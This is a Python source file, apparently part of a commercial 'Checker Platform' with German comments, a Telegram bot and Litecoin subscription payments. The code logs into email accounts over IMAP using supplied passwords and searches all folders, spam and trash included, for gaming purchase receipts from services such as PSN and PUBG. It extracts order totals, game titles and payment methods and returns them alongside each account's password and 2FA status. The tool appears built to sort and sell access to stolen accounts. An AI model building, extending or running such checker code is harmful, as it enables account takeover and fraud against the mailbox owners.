    for pat in GAMING_PRICE_PATTERNS:
        m = re.search(pat, t, re.I)
        if m:
            try:
                raw = m.group(1)
                v = float(raw.replace(".", "").replace(",", ".") if ("," in raw and raw.count(",") == 1 and "." in raw) else raw.replace(",", "."))
                if 0 < v < 100000:
                    return round(v, 2)
            except Exception:
                pass
    return 0.0

def _gaming_is_real_purchase(subject, body):
    if not subject and not body:
        return False
    t = ((subject or "") + " " + (body or "")).lower()
    t = re.sub(r"<[^>]+>", " ", t)
    t = re.sub(r"\s+", " ", t)
    for p in GAMING_EXCLUDE_PATTERNS:
        if re.search(p, t, re.I):
            return False
    for p in GAMING_ORDER_PATTERNS:
        if re.search(p, t, re.I):
            return True
    return False

def check_gaming(imap, e, p, has_2fa, stop_cb, targets, mode_name):
    """Gaming-Checker fuer PSN, Garena, PUBG, etc. Mehrsprachig."""
    try:
        imap.select("INBOX", readonly=True)
    except Exception:
        pass
    variants = ['(FROM "' + d + '")' for d in targets]
    gmail_q = None
    if is_gmail(e):
        gmail_q = " OR ".join("from:" + d for d in targets if "." in d and "@" not in d)
    try:
        folder_uids = search_in_all_folders(imap, variants, is_gmail_acc=is_gmail(e), gmail_query=gmail_q)
    except Exception:
        folder_uids = []
    # Fallback INBOX
    if not folder_uids:
        try:
            imap.select("INBOX", readonly=True)
            if is_gmail(e) and gmail_q:
                _u = sorted_uids(gmail_search(imap, gmail_q))
            else:
                _u = sorted_uids(search_uids(imap, variants))
        except Exception:
            _u = []
        folder_uids = [("INBOX", u) for u in _u]
    else:
        inbox_uids = [fu for fu in folder_uids if fu[0].upper() == "INBOX"]
        other_uids = [fu for fu in folder_uids if fu[0].upper() != "INBOX"]
        try:
            inbox_uids = sorted(inbox_uids, key=lambda x: int(x[1]), reverse=True)
        except Exception:
            pass
        try:
            other_uids = sorted(other_uids, key=lambda x: int(x[1]), reverse=True)
        except Exception:
            pass
        folder_uids = inbox_uids + other_uids
    
    orders = 0
    found = False
    total_sum = 0.0
    latest_subject = ""
    latest_product = ""
    latest_payment = ""
    latest_price = 0.0
    games_list = []
    payments_set = set()
    
    for folder, uid in folder_uids:
        if stop_cb():
            break
        try:
            try:
                imap.select(folder, readonly=True)
            except Exception:
                continue
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple):
                continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            body, pdfs = get_body_and_pdfs(msg)
            if not any(d.lower() in sender for d in targets):
                continue
            if not _gaming_is_real_purchase(subj, body):
                continue
            found = True
            orders += 1
            if not latest_subject:
                latest_subject = subj[:80]
            full = subj + " " + body
            # PDFs mit einbeziehen
            for pdf in pdfs:
                if PDF_OK:
                    try:
                        r = PdfReader(io.BytesIO(pdf))
                        for pg in r.pages[:3]:
                            full += " " + (pg.extract_text() or "")
                    except Exception:
                        pass
            # Spielname
            prod = _gaming_find_product(full)
            if prod and prod not in games_list:
                games_list.append(prod)
            if prod and not latest_product:
                latest_product = prod
            # Zahlungsart
            pay = _gaming_find_payment(full)
            if pay:
                payments_set.add(pay)
                if not latest_payment:
                    latest_payment = pay
            # Preis
            price = _gaming_find_price(full)
            if price > 0:
                total_sum += price
                if latest_price == 0:
                    latest_price = price
        except Exception:
            continue
    if not found or orders == 0:
        return None, "NO_TARGET"
    return {
        "email": e, "password": p, "has_2fa": has_2fa,
        "orders_count": orders,
        "total_eur": round(total_sum, 2),
        "payments": sorted(payments_set) if payments_set else ["keine Angabe"],
        "latest_subject": latest_subject,
        "game_product": latest_product,
        "game_list": games_list[:10],
        "payment_method": latest_payment or "keine Angabe",
        "last_price": round(latest_price, 2),
    }, None



# ===================== FOLDER HELPER (v25) =====================

# Ordner die komplett übersprungen werden (System-Ordner ohne Mails)
SKIP_FOLDERS = {
    "[gmail]", "[google mail]", "sent", "sent items", "sent messages",
    "gesendet", "gesendete objekte", "gesendete elemente",
    "drafts", "entwuerfe", "entwürfe",
    "outbox", "postausgang",
    "chats", "conversation history",
    "templates", "vorlagen",
    "notes", "notizen",
    "journal",
    "junk email", "junk-e-mail",   # Microsoft-Junk wird oft als "Junk E-Mail" gekennzeichnet, aber wir wollen ihn pruefen
}

# Ordner die WIRKLICH ignoriert werden — auch wenn sie Mails enthalten könnten
HARD_SKIP = {
    "[gmail]", "[google mail]", "sent", "sent items", "sent messages",
    "gesendet", "gesendete objekte", "gesendete elemente",
    "drafts", "entwuerfe", "entwürfe",
    "outbox", "postausgang",
}

def get_all_folders(imap):
    """Listet alle vorhandenen Ordner auf — inkl. Spam, Papierkorb, Unterordner."""
    folders = []
    try:
        typ, data = imap.list()
        if typ != "OK" or not data:
            return ["INBOX"]
        for raw in data:
            try:
                line = raw.decode("utf-8", errors="ignore") if isinstance(raw, bytes) else str(raw)
            except Exception:
                continue
            # Format: (\HasNoChildren) "/" "INBOX"
            # Wir extrahieren den letzten Teil in Anfuehrungszeichen
            m = re.search(r'"([^"]+)"\s*$', line)
            if not m:
                # Fallback: letztes Token
                parts = line.rsplit(" ", 1)
                name = parts[-1].strip('"') if parts else None
            else:
                name = m.group(1)
            if not name:
                continue
            # Ordner ist bereits als voller Pfad drin
            folders.append(name)
    except Exception:
        pass
    # Immer INBOX zuerst
    if "INBOX" not in folders:
        folders.insert(0, "INBOX")
    return folders

def should_skip_folder(name):
    """Soll dieser Ordner uebersprungen werden?"""
    if not name:
        return True
    low = name.lower().strip()
    if low in HARD_SKIP:
        return True
    if low.startswith("[gmail]/") or low.startswith("[google mail]/"):
        # Gmail-Systemordner ausser Spam/Trash
        rest = low.split("/", 1)[1]
        if rest in ("sent", "sent mail", "drafts", "important", "starred",
                    "chats", "scheduled", "outbox"):
            return True
    return False

def search_in_all_folders(imap, variants, is_gmail_acc=False, gmail_query=None):
    """Durchsucht ALLE Ordner (inkl. Spam + Papierkorb) und sammelt UIDs.
       Rueckgabe: Liste von (folder, uid) Tupeln."""
    results = []
    try:
        folders = get_all_folders(imap)
    except Exception:
        folders = ["INBOX"]
    for folder in folders:
        if should_skip_folder(folder):
            continue
        try:
            typ, _ = imap.select(folder, readonly=True)
            if typ != "OK":
                continue
        except Exception:
            continue
        try:
            if is_gmail_acc and gmail_query:
                try:
                    t, d = imap.uid("search", None, "X-GM-RAW", '"' + gmail_query + '"')
                    if t == "OK" and d and d[0]:
                        for uid in d[0].split():
                            results.append((folder, uid))
                        continue
                except Exception:
                    pass
            # Fallback: klassische Suche
            for v in variants:
                try:
                    r, d = imap.uid("search", None, v)
                    if r == "OK" and d and d[0]:
                        for uid in d[0].split():
                            results.append((folder, uid))
                except Exception:
                    continue
        except Exception:
            continue
    # Duplikate raus (folder+uid Kombination)
    seen = set()
    unique = []
    for folder, uid in results:
        key = (folder, uid)
        if key not in seen:
            seen.add(key)
            unique.append((folder, uid))
    return unique

def fetch_msg_from_folder(imap, folder, uid):
    """Holt eine Mail aus einem bestimmten Ordner."""
    try:
        typ, _ = imap.select(folder, readonly=True)
        if typ != "OK":
            return None
        t, md = imap.uid("fetch", uid, "(RFC822)")
        if t != "OK" or not md or not isinstance(md[0], tuple):
            return None
        return email.message_from_bytes(md[0][1])
    except Exception:
        return None


# ===================== BOOT =====================
if __name__ == "__main__":
    init_db()
    cleanup_old_sessions(30)
    start_ltc_rate_worker()
    start_ltc_watcher()
    start_backup_worker()
    start_subscription_renew_worker()
    try:
        _tok = get_login_bot_token()
        if _tok:
            reset_bot_webhook(_tok)
            _api = tg_api_for(_tok)
            urllib.request.urlopen(_api + "/getUpdates?offset=-1&timeout=0", timeout=8).read()
    except Exception: pass
    start_bot_workers()
    start_live_updates_worker()
    print(f"[+] Checker Platform v19.0")
    print(f"[+] DB: {DB_PATH}")
    print(f"[+] Owner TG: {OWNER_TG_ID}")
    print(f"[+] Modes: {len(ALL_MODES)} ({', '.join(ALL_MODES[:5])}, ...)")
    print(f"[+] Web: http://0.0.0.0:{WEB_PORT}")
    try:
        from waitress import serve
        print("[+] Server: waitress (production)")
        serve(app, host="0.0.0.0", port=WEB_PORT, threads=32, connection_limit=200,
              channel_timeout=120, cleanup_interval=30)
    except ImportError:
        print("[!] waitress nicht installiert → flask dev")
        app.run(host="0.0.0.0", port=WEB_PORT, debug=False, threaded=True)